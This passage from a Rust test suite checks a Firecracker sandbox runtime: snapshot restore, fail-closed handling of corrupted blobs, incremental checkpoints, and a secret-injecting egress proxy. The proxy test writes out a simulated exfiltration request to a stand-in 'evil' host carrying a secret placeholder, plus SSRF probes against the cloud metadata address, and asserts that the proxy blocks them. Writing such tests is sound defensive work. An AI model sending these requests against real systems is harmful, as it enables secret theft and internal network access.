        c_load["mem_backend"]["backend_path"]
            .as_str()
            .expect("child backend_path string"),
    );
    assert_eq!(p_backend_path, c_backend_path);
    assert!(
        p_backend_path.starts_with(runtime.storage().root().join("objects")),
        "zero-copy Full restore must point directly into immutable CAS objects/, got {}",
        p_backend_path.display()
    );
    assert_eq!(
        fs::read(&p_backend_path).expect("read backend CAS blob"),
        fs::read(&cas_mem_path).expect("read resolved CAS blob")
    );
    assert!(
        !parent_dir.join("restore.mem").exists(),
        "no restore.mem copy for Full snapshot"
    );
    assert!(
        !child_dir.join("restore.mem").exists(),
        "no restore.mem copy for Full fork"
    );

    // Verify CoW writable rootfs isolation: mutating child's writable rootfs must NOT affect parent!
    let parent_rootfs = runtime.storage().writable_rootfs_path("parent-sb");
    let child_rootfs = runtime.storage().writable_rootfs_path("child-sb");
    assert_ne!(parent_rootfs, child_rootfs);
    let parent_before = fs::read(&parent_rootfs).expect("read parent rootfs");
    fs::write(&child_rootfs, b"child-mutated-rootfs-data").expect("mutate child rootfs");
    let parent_after = fs::read(&parent_rootfs).expect("re-read parent rootfs");
    assert_eq!(
        parent_before, parent_after,
        "child rootfs mutation must never bleed into parent writable rootfs"
    );

    // Destroy child-sb -> MUST NOT delete immutable CAS memory blob!
    runtime.destroy(&child_id).expect("destroy child-sb");
    assert!(
        cas_mem_path.is_file(),
        "destroying zero-copy sandbox must NEVER delete immutable CAS blob"
    );
    assert_eq!(fs::read(&cas_mem_path).expect("read CAS blob"), mem_payload);

    // Destroy parent-sb -> immutable CAS blob STILL intact for future restores!
    runtime.destroy(&parent_id).expect("destroy parent-sb");
    assert!(
        cas_mem_path.is_file(),
        "destroying parent sandbox must NEVER delete immutable CAS blob"
    );

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

#[allow(clippy::too_many_lines)]
#[test]
fn chaos_corrupted_blob_and_missing_golden_fail_closed() {
    let root = unique_temp_dir("chaos");
    let fake_fc = write_fake_firecracker(&root);
    let kernel = root.join("vmlinux");
    let rootfs = root.join("rootfs.ext4");
    fs::write(&kernel, b"kernel").expect("write kernel");
    fs::write(&rootfs, b"chaos-rootfs-bytes").expect("write rootfs");

    let mut catalog = ProfileCatalog::builtin();
    let missing_golden = RuntimeProfile {
        name: "missing-gold".to_owned(),
        description: "Points at nonexistent golden snapshot".to_owned(),
        rootfs_ref: None,
        kernel_ref: None,
        golden_snapshot: Some(GoldenSnapshotRef {
            source_sandbox: "no-such-template".to_owned(),
            checkpoint_id: "cp-missing".to_owned(),
            working_set: None,
        }),
        boot_args: None,
        default_vcpu_count: 1,
        default_cpu_burst_vcpus: None,
        default_memory_mib: 256,
        default_disk_size_mib: None,
        max_vcpu_count: None,
        max_memory_mib: None,
        max_disk_size_mib: None,
        default_hard_ttl_ms: None,
        default_autopause_idle_ttl_ms: None,
        default_ephemeral: false,
        track_dirty_pages: true,
        evict_on_pause: false,
        prefer_uffd: false,
        balloon_mib: None,
        default_network_egress: None,
        smt: None,
        drive_io_engine: None,
        rootfs_cache_type: None,
        huge_pages: None,
        disk_bandwidth_mib_s: None,
        disk_iops_limit: None,
        pin_physical_cores: None,
        guest_page_cache_reclaim: None,
        required_capabilities: Vec::new(),
    };
    let corrupt_golden = RuntimeProfile {
        name: "corrupt-gold".to_owned(),
        description: "Points at golden snapshot whose CAS memory blob will be corrupted".to_owned(),
        golden_snapshot: Some(GoldenSnapshotRef {
            source_sandbox: "corrupt-template".to_owned(),
            checkpoint_id: "cp-corrupt".to_owned(),
            working_set: None,
        }),
        ..missing_golden.clone()
    };
    catalog.upsert(missing_golden).expect("upsert missing-gold");
    catalog.upsert(corrupt_golden).expect("upsert corrupt-gold");

    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.uffd_lazy_memory = false;
    config.profiles = catalog;
    let mut runtime = FirecrackerRuntime::new(config);

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 256,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // Part A: Missing golden snapshot cleanly falls back to cold-boot.
    let fallback_id = SandboxId::new("chaos-fallback").expect("valid id");
    let fallback_dir = root.join("state/sandboxes/chaos-fallback");
    let (srv, rx) = spawn_mock_fc_server(
        fallback_dir.join("firecracker.sock"),
        fallback_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let missing_policy = SandboxPolicy {
        profile: Some("missing-gold".to_owned()),
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&fallback_id, &spec, &missing_policy)
        .expect("missing golden snapshot should fall back cleanly to cold boot");
    srv.join().expect("fallback server exit");
    let reqs = rx.recv().expect("fallback requests");
    assert!(
        reqs.iter()
            .any(|(line, _)| line.starts_with("PUT /boot-source ")),
        "expected cold-boot PUT /boot-source after missing golden fallback"
    );
    runtime
        .destroy(&fallback_id)
        .expect("destroy fallback sandbox");

    // Part B: Commit a golden checkpoint, then corrupt 1 byte of its CAS memory blob on disk.
    let base_blob = runtime.storage().put_file(&rootfs).expect("import rootfs");
    let seed_writable = runtime
        .storage()
        .create_writable_layer("corrupt-template", &base_blob.digest)
        .expect("seed writable");
    let vmstate = root.join("corrupt.vmstate");
    let mem = root.join("corrupt.mem");
    fs::write(&vmstate, b"vmstate").expect("write vmstate");
    // Use < VERIFIED_CACHE_MIN_BYTES (small) AND also change mtime/bytes so corruption is caught.
    fs::write(&mem, vec![0x11_u8; 4 * PAGE]).expect("write mem");
    let manifest = runtime
        .storage()
        .commit_checkpoint(
            "corrupt-template",
            "cp-corrupt",
            &base_blob.digest,
            &seed_writable.path,
            &vmstate,
            &mem,
        )
        .expect("commit golden checkpoint");
    runtime
        .storage()
        .unpin_owner("corrupt-template")
        .expect("unpin template");

    // Flip 1 byte in the immutable CAS object on disk!
    let cas_mem_path = runtime
        .storage()
        .resolve(&manifest.memory.as_ref().expect("memory").digest)
        .expect("resolve CAS memory object");
    let mut corrupted = fs::read(&cas_mem_path).expect("read CAS object");
    corrupted[123] ^= 0xFF;
    fs::write(&cas_mem_path, &corrupted).expect("corrupt CAS object on disk");

    // Part B1: open_memory_snapshot_view MUST fail closed with CorruptBlob.
    let view_err = runtime
        .storage()
        .open_memory_snapshot_view(&manifest)
        .expect_err("corrupted CAS memory blob must fail open_memory_snapshot_view");
    assert!(
        matches!(view_err, StorageError::CorruptBlob { .. }),
        "expected StorageError::CorruptBlob, got {view_err:?}"
    );

    // Part B2: launch_with_policy with corrupted golden snapshot MUST fail closed,
    // NEVER silently falling back to cold boot!
    let corrupt_id = SandboxId::new("chaos-corrupt").expect("valid id");
    let corrupt_policy = SandboxPolicy {
        profile: Some("corrupt-gold".to_owned()),
        ..SandboxPolicy::default()
    };
    let launch_err = runtime
        .launch_with_policy(&corrupt_id, &spec, &corrupt_policy)
        .expect_err("corrupted golden snapshot must fail closed");
    assert!(
        matches!(
            launch_err,
            FirecrackerRuntimeError::Storage(StorageError::CorruptBlob { .. })
        ),
        "expected Storage(CorruptBlob), got {launch_err:?}"
    );

    // Verify no leaked sandbox directory for failed corrupt launch.
    assert!(!root.join("state/sandboxes/chaos-corrupt").exists());

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

// ============================================================================
// Wave 5 Hard Correctness & Security Oracles
// ============================================================================

/// Oracle 5: 5-generation block-level incremental disk diff + automatic memory
/// layer compaction + bit-for-bit disk & RAM restore + fail-closed corruption.
#[allow(clippy::too_many_lines)]
#[test]
fn disk_delta_and_memory_compaction_oracle() {
    use mabox_storage::{DISK_DELTA_BLOCK_BYTES, disk_delta_stats};

    let root = unique_temp_dir("wave5-disk-compact");
    let store = LayerStore::new(root.join("storage")).with_max_memory_layers(Some(3));

    let block_bytes = usize::try_from(DISK_DELTA_BLOCK_BYTES).expect("usize");
    let disk_blocks = 128_usize; // 512 KiB ext4-like image
    let disk_bytes = disk_blocks * block_bytes;
    let mem_pages = 64_usize; // 256 KiB guest RAM
    let mem_bytes = mem_pages * PAGE;

    let mut base_disk = vec![0_u8; disk_bytes];
    for block in 0..disk_blocks {
        let content = make_page(0xD15C_0000, block);
        base_disk[block * block_bytes..(block + 1) * block_bytes].copy_from_slice(&content);
    }
    let base_disk_path = root.join("base.ext4");
    fs::write(&base_disk_path, &base_disk).expect("write base ext4");
    let base_blob = store.put_file(&base_disk_path).expect("put base ext4");

    let writable = store
        .create_writable_layer("sb-w5", &base_blob.digest)
        .expect("create writable layer");

    let mut oracle_disk = base_disk.clone();
    let mut oracle_mem = vec![0_u8; mem_bytes];
    for page in 0..mem_pages {
        if page % 3 == 0 {
            let content = make_page(0xAE00_0001, page);
            oracle_mem[page * PAGE..(page + 1) * PAGE].copy_from_slice(&content);
        }
    }

    let vmstate = root.join("vmstate.bin");
    fs::write(&vmstate, b"firecracker-vmstate-v5").expect("write vmstate");

    // Gen 1 (Full checkpoint): dirty 2 disk blocks (8 KiB out of 512 KiB).
    for block in [3_usize, 77_usize] {
        let updated = make_page(0xD15C_0001, block);
        oracle_disk[block * block_bytes..(block + 1) * block_bytes].copy_from_slice(&updated);
    }
    fs::write(&writable.path, &oracle_disk).expect("write gen1 disk");
    let mem_full_path = root.join("gen1.mem");
    fs::write(&mem_full_path, &oracle_mem).expect("write gen1 mem");

    let cp1 = store
        .commit_checkpoint(
            "sb-w5",
            "cp-1",
            &base_blob.digest,
            &writable.path,
            &vmstate,
            &mem_full_path,
        )
        .expect("commit gen1");
    assert_eq!(cp1.writable_layer.digest, base_blob.digest);
    assert!(cp1.writable_delta.is_some());
    assert_eq!(
        disk_delta_stats(&cp1),
        (
            u64::try_from(2 * block_bytes).expect("u64"),
            u64::try_from(disk_bytes).expect("u64")
        )
    );
    assert_eq!(cp1.memory_layers.len(), 0);

    // Gens 2..=5 (Incremental checkpoints): dirty 1-2 disk blocks & 2 memory pages each.
    // With max_memory_layers = Some(3):
    //   gen2 -> 1 layer
    //   gen3 -> 2 layers
    //   gen4 -> 3 layers
    //   gen5 -> exceeds 3 -> automatically compacts into 1 delta layer while keeping
    //           base memory pinned to cp-1!
    let base_memory_ref = cp1.memory.clone();
    let mut parent_id = "cp-1".to_owned();
    let mut last_manifest = cp1;
    for generation in 2_usize..=5_usize {
        if generation == 2 {
            // Revert block 3 back to base and dirty blocks 10 and 11 (coalesced extent!).
            oracle_disk[3 * block_bytes..4 * block_bytes]
                .copy_from_slice(&base_disk[3 * block_bytes..4 * block_bytes]);
            for block in [10_usize, 11_usize] {
                let updated = make_page(0xD15C_0000 + generation as u64, block);
                oracle_disk[block * block_bytes..(block + 1) * block_bytes]
                    .copy_from_slice(&updated);
            }
        } else {
            let block = 20 + generation * 5;
            let updated = make_page(0xD15C_0000 + generation as u64, block);
            oracle_disk[block * block_bytes..(block + 1) * block_bytes].copy_from_slice(&updated);
        }
        fs::write(&writable.path, &oracle_disk).expect("write gen disk");

        // Use 16 KiB-aligned (4-page) sparse memory extents so SEEK_DATA holes
        // are exact on both 4 KiB Linux ext4/tmpfs and 16 KiB Apple Silicon APFS.
        let extent_start = generation * 8;
        let mut extent_bytes = Vec::with_capacity(4 * PAGE);
        for sub in 0..4_usize {
            let page_idx = extent_start + sub;
            let page_data = make_page(0xAE00_0000 + generation as u64, page_idx);
            oracle_mem[page_idx * PAGE..(page_idx + 1) * PAGE].copy_from_slice(&page_data);
            extent_bytes.extend_from_slice(&page_data);
        }

        let diff_path = root.join(format!("gen{generation}.diff.mem"));
        write_sparse_diff_file(
            &diff_path,
            u64::try_from(mem_bytes).expect("u64"),
            &[(extent_start, &extent_bytes)],
        );

        let cp_id = format!("cp-{generation}");
        let manifest = store
            .commit_incremental_checkpoint(
                "sb-w5",
                &cp_id,
                "sb-w5",
                &parent_id,
                &base_blob.digest,
                &writable.path,
                &vmstate,
                &diff_path,
            )
            .expect("commit incremental gen");

        assert_eq!(
            manifest.writable_layer.digest, base_blob.digest,
            "sparse dirty ext4 must keep base_layer ref without re-uploading full rootfs"
        );
        let (delta_bytes, logical_bytes) = disk_delta_stats(&manifest);
        assert_eq!(logical_bytes, u64::try_from(disk_bytes).expect("u64"));
        assert!(
            delta_bytes <= u64::try_from(8 * block_bytes).expect("u64"),
            "gen {generation} disk delta should stay tiny, got {delta_bytes}"
        );

        assert_eq!(
            manifest.memory, base_memory_ref,
            "gen {generation} must keep base memory pinned to cp-1"
        );
        if generation < 5 {
            assert_eq!(manifest.memory_layers.len(), generation - 1);
        } else {
            assert_eq!(
                manifest.memory_layers.len(),
                1,
                "gen 5 must automatically compact 4 incremental layers into 1 delta layer"
            );
            let compacted_packed = manifest.memory_layers[0]
                .packed_blob
                .as_ref()
                .expect("compacted gen 5 delta layer must have a packed blob");
            assert!(
                compacted_packed.bytes < u64::try_from(mem_bytes).expect("u64"),
                "compacted delta blob ({}) must stay smaller than full guest memory ({mem_bytes})",
                compacted_packed.bytes
            );
        }
        parent_id = cp_id;
        last_manifest = manifest;
    }

    // Restore gen 5 into a fresh sandbox and verify BOTH disk AND memory bit-for-bit!
    let prepared = store
        .prepare_checkpoint_as("sb-w5-restored", "sb-w5", "cp-5")
        .expect("prepare restored sandbox");
    let restored_disk = fs::read(&prepared.writable_rootfs).expect("read restored disk");
    assert_eq!(
        restored_disk, oracle_disk,
        "restored ext4 disk must match oracle bit-for-bit across 5 generations"
    );

    let view = store
        .open_memory_snapshot_view(&prepared.manifest)
        .expect("open compacted memory view");
    let mut page_buf = vec![0_u8; PAGE];
    for page in 0..mem_pages {
        let offset = u64::try_from(page * PAGE).expect("u64");
        let kind = view.read_at(offset, &mut page_buf).expect("read page");
        let expected = &oracle_mem[page * PAGE..(page + 1) * PAGE];
        if expected.iter().all(|b| *b == 0) {
            assert_eq!(kind, MemoryReadKind::Zero);
        } else {
            assert_eq!(kind, MemoryReadKind::Data);
        }
        assert_eq!(
            page_buf.as_slice(),
            expected,
            "restored memory page {page} diverged after auto-compaction"
        );
    }
    store
        .abort_prepared_checkpoint(&prepared)
        .expect("cleanup prepared checkpoint");

    // Chaos check: corrupt 1 byte in the packed disk delta blob -> MUST fail closed!
    let delta_blob_digest = last_manifest
        .writable_delta
        .as_ref()
        .and_then(|delta| delta.packed_blob.as_ref())
        .expect("gen 5 should have a packed disk delta blob")
        .digest
        .clone();
    let delta_cas_path = store
        .resolve(&delta_blob_digest)
        .expect("resolve packed disk delta CAS path");
    let mut corrupted = fs::read(&delta_cas_path).expect("read disk delta CAS blob");
    corrupted[0] ^= 0xAA;
    fs::write(&delta_cas_path, &corrupted).expect("corrupt disk delta blob on disk");

    let corrupt_err = store
        .prepare_checkpoint_as("sb-w5-corrupt", "sb-w5", "cp-5")
        .expect_err("corrupted disk delta blob must fail closed");
    assert!(
        matches!(corrupt_err, StorageError::CorruptBlob { .. }),
        "expected StorageError::CorruptBlob, got {corrupt_err:?}"
    );

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

/// Oracle 6: Built-in zero-lock `vsock` egress allowlist + TLS MITM placeholder
/// secret injection + cross-host exfil block + SSRF block + fail-closed missing secret.
#[allow(clippy::too_many_lines)]
#[test]
fn vsock_egress_proxy_secret_injection_and_exfil_oracle() {
    use std::collections::BTreeMap;
    use std::net::{IpAddr, Ipv4Addr, TcpListener};
    use std::sync::Arc;

    use mabox_control::{NetworkAction, NetworkPolicy, SecretBinding};
    use mabox_proxy::EphemeralCa;
    use openssl::x509::X509;
    use rustls::{ClientConfig, ClientConnection, RootCertStore, ServerConnection, StreamOwned};
    use rustls_pki_types::{CertificateDer, ServerName};

    let root = unique_temp_dir("wave5-proxy-oracle");
    let fake_fc = write_fake_firecracker(&root);
    let rootfs = root.join("base.ext4");
    let kernel = root.join("vmlinux");
    fs::write(&rootfs, b"wave5-proxy-rootfs").expect("write rootfs");
    fs::write(&kernel, b"wave5-kernel").expect("write kernel");

    // Spin up a real local TLS upstream server for `api.allowed.test` that echoes
    // the received Authorization header back in the HTTP response body.
    let upstream_ca = EphemeralCa::generate().expect("generate upstream CA");
    let upstream_tls_cfg = upstream_ca
        .server_config_for_host("api.allowed.test")
        .expect("mint upstream leaf cert");
    let upstream_listener = TcpListener::bind("127.0.0.1:0").expect("bind upstream TLS");
    let upstream_port = upstream_listener
        .local_addr()
        .expect("upstream addr")
        .port();
    let (captured_tx, captured_rx) = mpsc::channel::<String>();
    let upstream_thread = thread::spawn(move || {
        let (tcp, _) = upstream_listener.accept().expect("accept upstream TLS");
        let conn = ServerConnection::new(upstream_tls_cfg).expect("server tls conn");
        let mut tls = StreamOwned::new(conn, tcp);
        let mut raw = vec![0_u8; 4096];
        let mut total = 0_usize;
        while total < raw.len() {
            let n = tls.read(&mut raw[total..]).expect("read upstream req");
            if n == 0 {
                break;
            }
            total += n;
            if raw[..total].windows(4).any(|w| w == b"\r\n\r\n") {
                break;
            }
        }
        let req_text = String::from_utf8_lossy(&raw[..total]).into_owned();
        let _ = captured_tx.send(req_text.clone());
        let resp_body = format!("echo:{req_text}");
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
            resp_body.len()
        );
        tls.write_all(resp.as_bytes()).expect("write upstream resp");
        let _ = tls.flush();
    });

    let real_secret = "sk-live-real-secret-999";
    let mut config = FirecrackerRuntimeConfig::new(&fake_fc, &kernel, root.join("state"));
    config.secret_overrides = BTreeMap::from([(
        "env://MABOX_ORACLE_OPENAI_KEY".to_owned(),
        real_secret.to_owned(),
    )]);
    config.proxy_extra_upstream_ca_pem = Some(upstream_ca.ca_cert_pem().to_owned());
    config.proxy_dns_overrides = BTreeMap::from([
        (
            "api.allowed.test".to_owned(),
            IpAddr::V4(Ipv4Addr::LOCALHOST),
        ),
        (
            "evil.allowed.test".to_owned(),
            IpAddr::V4(Ipv4Addr::LOCALHOST),
        ),
    ]);
    let mut runtime = FirecrackerRuntime::new(config);

    let spec = SandboxSpec {
        image_ref: rootfs.display().to_string(),
        vcpu_count: 1,
        memory_mib: 128,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    // 1. Fail-closed test: missing secret_ref must reject launch cleanly with zero leaks.
    let bad_id = SandboxId::new("proxy-missing-secret").expect("valid id");
    let bad_policy = SandboxPolicy {
        network: NetworkPolicy {
            default_egress: NetworkAction::Deny,
            allowed_hosts: vec!["api.allowed.test".to_owned()],
            ..NetworkPolicy::default()
        },
        secrets: vec![SecretBinding {
            env_name: "MISSING_KEY".to_owned(),
            secret_ref: "env://MABOX_DEFINITELY_UNSET_SECRET_99999".to_owned(),
            placeholder: String::new(),
            allowed_hosts: vec!["api.allowed.test".to_owned()],
        }],
        ..SandboxPolicy::default()
    };
    let err = runtime
        .launch_with_policy(&bad_id, &spec, &bad_policy)
        .expect_err("missing host secret must fail closed");
    assert!(
        matches!(err, FirecrackerRuntimeError::Policy(_)),
        "expected Policy error, got {err:?}"
    );
    assert!(
        !root
            .join("state/sandboxes/proxy-missing-secret/guest.vsock_1025")
            .exists(),
        "failed launch must not leak proxy socket"
    );

    // 2. Launch sandbox with built-in vsock proxy + placeholder secret injection.
    let id = SandboxId::new("proxy-sandbox").expect("valid id");
    let sandbox_dir = root.join("state/sandboxes/proxy-sandbox");
    let (fc_srv, _fc_rx) = spawn_mock_fc_server(
        sandbox_dir.join("firecracker.sock"),
        sandbox_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let policy = SandboxPolicy {
        network: NetworkPolicy {
            default_ingress: NetworkAction::Deny,
            default_egress: NetworkAction::Deny,
            allowed_hosts: vec![
                "api.allowed.test".to_owned(),
                "evil.allowed.test".to_owned(),
            ],
            blocked_hosts: vec!["blocked.allowed.test".to_owned()],
            allow_private_ips: true,
            rules: Vec::new(),
            ..NetworkPolicy::default()
        },
        secrets: vec![SecretBinding {
            env_name: "OPENAI_API_KEY".to_owned(),
            secret_ref: "env://MABOX_ORACLE_OPENAI_KEY".to_owned(),
            placeholder: String::new(),
            allowed_hosts: vec!["api.allowed.test".to_owned()],
        }],
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&id, &spec, &policy)
        .expect("launch with built-in proxy should succeed");
    fc_srv.join().expect("mock fc server exit");

    // 3. Verify ZERO plaintext secret in policy.json or guest proxy_env!
    let policy_json =
        fs::read_to_string(sandbox_dir.join("policy.json")).expect("read policy.json");
    assert!(
        !policy_json.contains(real_secret),
        "plaintext secret MUST NEVER be written to policy.json"
    );
    let proxy_env = runtime.proxy_env(&id).expect("proxy_env should exist");
    assert_eq!(
        proxy_env.get("HTTP_PROXY").map(String::as_str),
        Some("http://127.0.0.1:8118")
    );
    let placeholder = proxy_env
        .get("OPENAI_API_KEY")
        .expect("placeholder injected into proxy_env")
        .clone();
    assert!(
        placeholder.starts_with("mabox_secret_"),
        "placeholder must use mabox_secret_ prefix, got {placeholder}"
    );
    assert_ne!(placeholder, real_secret);
    assert!(
        !proxy_env.values().any(|v| v.contains(real_secret)),
        "real secret must never appear in guest env"
    );

    let proxy_uds = runtime
        .proxy_socket_path(&id)
        .expect("proxy socket should be active")
        .to_path_buf();
    assert!(proxy_uds.exists(), "guest.vsock_1025 UDS must exist");
    let ca_pem = runtime
        .proxy_ca_cert_pem(&id)
        .expect("proxy CA PEM should exist")
        .to_owned();
    assert_eq!(
        fs::read_to_string(sandbox_dir.join("proxy-ca.pem")).expect("read proxy-ca.pem"),
        ca_pem
    );

    // 4. Live TLS MITM secret injection over guest.vsock_1025 UDS!
    let mut uds = UnixStream::connect(&proxy_uds).expect("connect proxy UDS");
    let connect_req = format!(
        "CONNECT api.allowed.test:{upstream_port} HTTP/1.1\r\nHost: api.allowed.test:{upstream_port}\r\n\r\n"
    );
    uds.write_all(connect_req.as_bytes())
        .expect("write CONNECT");
    let mut connect_resp = Vec::new();
    let mut byte = [0_u8; 1];
    while !connect_resp.ends_with(b"\r\n\r\n") {
        uds.read_exact(&mut byte).expect("read CONNECT resp");
        connect_resp.push(byte[0]);
    }
    let connect_str = String::from_utf8_lossy(&connect_resp);
    assert!(
        connect_str.starts_with("HTTP/1.1 200"),
        "expected 200 on allowed CONNECT, got {connect_str}"
    );

    let mut ca_store = RootCertStore::empty();
    let ca_x509 = X509::from_pem(ca_pem.as_bytes()).expect("parse proxy CA PEM");
    ca_store
        .add(CertificateDer::from(ca_x509.to_der().expect("ca der")))
        .expect("add proxy CA root");
    let client_tls_cfg = Arc::new(
        ClientConfig::builder_with_provider(Arc::new(rustls::crypto::ring::default_provider()))
            .with_safe_default_protocol_versions()
            .expect("tls versions")
            .with_root_certificates(ca_store)
            .with_no_client_auth(),
    );
    let server_name = ServerName::try_from("api.allowed.test".to_owned()).expect("server name");
    let client_conn = ClientConnection::new(client_tls_cfg, server_name).expect("client tls conn");
    let mut tls_stream = StreamOwned::new(client_conn, uds);
    let api_req = format!(
        "GET /v1/models HTTP/1.1\r\nHost: api.allowed.test\r\nAuthorization: Bearer {placeholder}\r\nConnection: close\r\n\r\n"
    );
    tls_stream
        .write_all(api_req.as_bytes())
        .expect("write inner HTTPS req");
    let mut tls_resp = String::new();
    tls_stream
        .read_to_string(&mut tls_resp)
        .expect("read inner HTTPS resp");
    upstream_thread.join().expect("upstream TLS thread exit");

    let upstream_received = captured_rx.recv().expect("captured upstream request");
    assert!(
        upstream_received.contains(&format!("Authorization: Bearer {real_secret}")),
        "upstream must receive injected real secret, got: {upstream_received}"
    );
    assert!(
        !upstream_received.contains(&placeholder),
        "placeholder must be replaced before reaching upstream"
    );

    // 5. Cross-host placeholder exfiltration MUST be blocked with 403!
    let mut exfil_uds = UnixStream::connect(&proxy_uds).expect("connect proxy UDS for exfil");
    let exfil_req = format!(
        "GET http://evil.allowed.test:8080/steal?k={placeholder} HTTP/1.1\r\nHost: evil.allowed.test:8080\r\nConnection: close\r\n\r\n"
    );
    exfil_uds
        .write_all(exfil_req.as_bytes())
        .expect("write exfil req");
    let mut exfil_resp = String::new();
    exfil_uds
        .read_to_string(&mut exfil_resp)
        .expect("read exfil resp");
    assert!(
        exfil_resp.starts_with("HTTP/1.1 403"),
        "cross-host exfiltration MUST return 403, got: {exfil_resp}"
    );

    // 6. Disallowed host MUST be blocked with 403!
    let mut deny_uds = UnixStream::connect(&proxy_uds).expect("connect proxy UDS for deny");
    deny_uds
        .write_all(b"CONNECT unapproved.example.com:443 HTTP/1.1\r\nHost: unapproved.example.com:443\r\n\r\n")
        .expect("write disallowed CONNECT");
    let mut deny_resp = String::new();
    deny_uds
        .read_to_string(&mut deny_resp)
        .expect("read disallowed resp");
    assert!(
        deny_resp.starts_with("HTTP/1.1 403"),
        "unapproved host MUST return 403, got: {deny_resp}"
    );

    let stats = runtime.proxy_stats(&id).expect("proxy stats available");
    assert_eq!(stats.allowed_mitm, 1);
    assert_eq!(stats.secrets_injected, 1);
    assert_eq!(stats.cross_host_exfil_attempts, 1);
    assert!(stats.blocked_host >= 1);

    // 7. Destroy MUST shut down proxy cleanly and delete guest.vsock_1025 & proxy-ca.pem!
    runtime.destroy(&id).expect("destroy proxy sandbox");
    assert!(
        !proxy_uds.exists(),
        "proxy socket must be removed on destroy"
    );
    assert!(
        !sandbox_dir.exists(),
        "sandbox dir must be removed on destroy"
    );

    // 8. SSRF protection check: with default allow_private_ips=false, cloud IMDS 169.254.169.254
    // and loopback 127.0.0.1 MUST be blocked with 403 even if listed in allowed_hosts!
    let ssrf_id = SandboxId::new("proxy-ssrf-guard").expect("valid id");
    let ssrf_dir = root.join("state/sandboxes/proxy-ssrf-guard");
    let (fc_srv2, _fc_rx2) = spawn_mock_fc_server(
        ssrf_dir.join("firecracker.sock"),
        ssrf_dir.join("firecracker.pid"),
        "PUT /actions ",
    );
    let ssrf_policy = SandboxPolicy {
        network: NetworkPolicy {
            default_egress: NetworkAction::Deny,
            allowed_hosts: vec!["169.254.169.254".to_owned(), "127.0.0.1".to_owned()],
            allow_private_ips: false,
            ..NetworkPolicy::default()
        },
        ..SandboxPolicy::default()
    };
    runtime
        .launch_with_policy(&ssrf_id, &spec, &ssrf_policy)
        .expect("launch ssrf-guarded sandbox");
    fc_srv2.join().expect("mock fc server 2 exit");

    let ssrf_uds_path = runtime
        .proxy_socket_path(&ssrf_id)
        .expect("ssrf proxy socket")
        .to_path_buf();
    for target in ["169.254.169.254:80", "127.0.0.1:8080"] {
        let mut s = UnixStream::connect(&ssrf_uds_path).expect("connect ssrf proxy");
        let req = format!("CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n");
        s.write_all(req.as_bytes()).expect("write ssrf CONNECT");
        let mut resp = String::new();
        s.read_to_string(&mut resp).expect("read ssrf resp");
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "SSRF target {target} MUST be blocked with 403, got: {resp}"
        );
    }
    let ssrf_stats = runtime.proxy_stats(&ssrf_id).expect("ssrf stats");
    assert_eq!(ssrf_stats.blocked_ip, 2);
    runtime.destroy(&ssrf_id).expect("destroy ssrf sandbox");

    fs::remove_dir_all(&root).expect("cleanup temp dir");
}

/// Oracle 7: Real `GuestAgentClient` <-> `mabox_guest_agent::GuestAgent` over a
/// Firecracker-compatible Unix vsock bridge verifying env injection, timeout kill,
/// and native binary filesystem RPCs (`write_file`, `stat_path`, `read_file`, `list_dir`).
#[allow(clippy::too_many_lines)]
#[test]
fn streaming_exec_and_native_fs_protocol_oracle() {
    use std::collections::BTreeMap;

    use mabox_guest_agent::GuestAgent;
    use mabox_node::{GUEST_AGENT_PORT, GuestAgentClient, GuestAgentError};

    let root = unique_temp_dir("wave5-guest-rpc");
    let vsock_path = root.join("guest.vsock");
    let listener = UnixListener::bind(&vsock_path).expect("bind mock vsock");

    // Serve exactly 7 sequential requests (matching the 7 client calls below).
    let server = thread::spawn(move || {
        let agent = GuestAgent::default();
        for _ in 0..7 {
            let (stream, _) = listener.accept().expect("accept vsock client");
            let mut reader = BufReader::new(stream.try_clone().expect("clone stream"));
            let mut handshake = String::new();
            reader
                .read_line(&mut handshake)
                .expect("read vsock CONNECT");
            assert_eq!(handshake.trim(), format!("CONNECT {GUEST_AGENT_PORT}"));
            let mut writer = stream;
            writeln!(writer, "OK {GUEST_AGENT_PORT}").expect("write vsock OK");
            writer.flush().expect("flush vsock OK");
            agent
                .serve_one(&mut reader, &mut writer)
                .expect("serve guest RPC frame");
        }
    });

    let client = GuestAgentClient::new(&vsock_path, GUEST_AGENT_PORT);

    // 1. Exec with custom env var.
    let env = BTreeMap::from([("MABOX_ORACLE_VAR".to_owned(), "wave5-ok".to_owned())]);
    let out = client
        .exec_with_options(
            1,
            "/bin/sh",
            vec![
                "-c".to_owned(),
                "printf %s \"$MABOX_ORACLE_VAR\"".to_owned(),
            ],
            None,
            env,
            Some(5_000),
        )
        .expect("exec with env should succeed");
    assert_eq!(out.exit_code, 0);
    assert_eq!(out.stdout, b"wave5-ok");

    // 2. Exec with tight timeout_ms kills hanging child and returns exec_timed_out!
    let started = Instant::now();
    let timed_out = client
        .exec_with_options(
            2,
            "/bin/sleep",
            vec!["5".to_owned()],
            None,
            BTreeMap::new(),
            Some(150),
        )
        .expect_err("sleeping command must time out");
    assert!(
        matches!(timed_out, GuestAgentError::Remote { ref code, .. } if code == "exec_timed_out"),
        "expected exec_timed_out remote error, got {timed_out:?}"
    );
    assert!(
        started.elapsed() < Duration::from_secs(2),
        "timeout kill took too long: {:?}",
        started.elapsed()
    );

    // 3. Native write_file with arbitrary binary bytes (including NULs) and parent creation.
    let nested_dir = root.join("fs/sub");
    let file_path = nested_dir.join("payload.bin");
    let binary_payload = b"\x00\x01\xffhello-wave5\n".to_vec();
    let written = client
        .write_file(
            3,
            file_path.display().to_string(),
            binary_payload.clone(),
            Some(0o640),
            true,
        )
        .expect("write_file should succeed");
